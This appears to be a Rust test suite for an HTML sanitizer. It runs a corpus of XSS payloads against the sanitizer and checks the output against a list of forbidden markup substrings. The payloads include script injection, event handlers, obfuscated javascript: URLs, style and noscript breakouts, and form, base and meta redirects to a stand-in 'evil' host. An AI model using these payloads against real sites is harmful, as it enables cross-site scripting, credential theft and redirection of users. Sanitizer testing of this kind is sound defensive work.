//! XSS payload corpus: no script-capable markup may survive.

mod common;
use common::{block, body_lower, body_outside_style_text};

/// Substrings that must never appear in a sanitized body.
const FORBIDDEN: &[&str] = &[
    "<script",
    "onerror",
    "onload",
    "onclick",
    "onmouseover",
    "javascript:",
    "vbscript:",
    "<iframe",
    "<object",
    "<embed",
    "<form",
    "<input",
    "<base",
    "<meta",
    "<link",
    "<svg",
    "srcdoc",
    "<math",
    "formaction",
    "<button",
    "<textarea",
    "<select",
];

const PAYLOADS: &[&str] = &[
    "<script>alert(1)</script>",
    "<SCRIPT SRC=//evil/x.js></SCRIPT>",
    "<img src=x onerror=alert(1)>",
    "<img src=\"x\" ONERROR=\"alert(1)\">",
    "<a href=\"javascript:alert(1)\">x</a>",
    "<a href=\"JaVaScRiPt:alert(1)\">x</a>",
    "<a href=\"jav&#x09;ascript:alert(1)\">x</a>",
    "<a href=\"jav&#x0A;ascript:alert(1)\">x</a>",
    "<a href=\"&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)\">x</a>",
    "<a href=\"  javascript:alert(1)\">x</a>",
    "<a href=\"\u{1}javascript:alert(1)\">x</a>",
    "<a href=\"vbscript:msgbox(1)\">x</a>",
    "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
    "<svg onload=alert(1)>",
    "<svg><script>alert(1)</script></svg>",
    "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>",
    "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
    "<iframe src=\"javascript:alert(1)\"></iframe>",
    "<form action=\"https://evil/\"><input name=a><button>go</button></form>",
    "<input type=image src=x onerror=alert(1)>",
    "<meta http-equiv=\"refresh\" content=\"0;url=https://evil/\">",
    "<base href=\"https://evil/\">",
    "<link rel=stylesheet href=\"https://evil/x.css\">",
    "<object data=\"javascript:alert(1)\"></object>",
    "<embed src=\"javascript:alert(1)\">",
    "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
    "<body onload=alert(1)>hi</body>",
    "<div onmouseover=\"alert(1)\">x</div>",
    "<img src=\"javascript:alert(1)\">",
    "<table background=\"javascript:alert(1)\"><tr><td>x</td></tr></table>",
    "<img src=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
    "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
    "<div style=\"width:expression(alert(1))\">x</div>",
    "<img src=x onerror=alert(1) //",
    "<<script>alert(1);//<</script>",
    "<svg><style>&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;</style></svg>",
    "<math><style><img src=x onerror=alert(1)></style></math>",
    "<style></style><script>alert(1)</script>",
    "<select><style><img src=x onerror=alert(1)></style></select>",
    "<style><!--</style><script>alert(1)//--></style>",
];

#[test]
fn no_script_capable_markup_survives() {
    for payload in PAYLOADS {
        let body = body_outside_style_text(&block(payload).document);
        for bad in FORBIDDEN {
            assert!(!body.contains(bad), "payload {payload:?} left {bad:?} in {body:?}");
        }
    }
}

#[test]
fn expression_in_style_attribute_is_left_to_csp_but_not_script_markup() {
    let doc = block("<div style=\"width:expression(alert(1))\">x</div>").document;
    assert!(doc.contains("Content-Security-Policy"));
    assert!(!body_lower(&doc).contains("<script"));
}

#[test]
fn style_text_cannot_close_its_element_into_markup() {
    let body = block("<svg><style>&lt;/style&gt;&lt;script&gt;alert(1)&lt;/script&gt;</style></svg>").document;
    // Whatever is emitted, a literal "</style><script" must not appear.
    assert!(!body.to_ascii_lowercase().contains("</style><script"));
}

#[test]
fn links_get_rel_noopener_noreferrer() {
    let body = block("<a href=\"https://example.com/\">x</a>").document;
    assert!(body.contains("rel=\"noopener noreferrer\""));
    assert!(body.contains("href=\"https://example.com/\""));
}

#[test]
fn safe_schemes_survive() {
    let body = block("<a href=\"mailto:a@b.c\">m</a><a href=\"#top\">t</a>").document;
    assert!(body.contains("mailto:a@b.c"));
    assert!(body.contains("#top"));
}

#[test]
fn data_urls_only_as_images() {
    let ok = block("<img src=\"data:image/png;base64,AAAA\">").document;
    assert!(ok.contains("data:image/png;base64,AAAA"));
    let bad = block("<a href=\"data:image/png;base64,AAAA\">x</a>").document;
    assert!(!body_lower(&bad).contains("data:"));
}

#[test]
fn comments_and_doctype_do_not_leak_conditional_content() {
    let body = body_lower(&block("<!--[if mso]><script>alert(1)</script><![endif]--><p>a</p>").document);
    assert!(!body.contains("<script"));
}
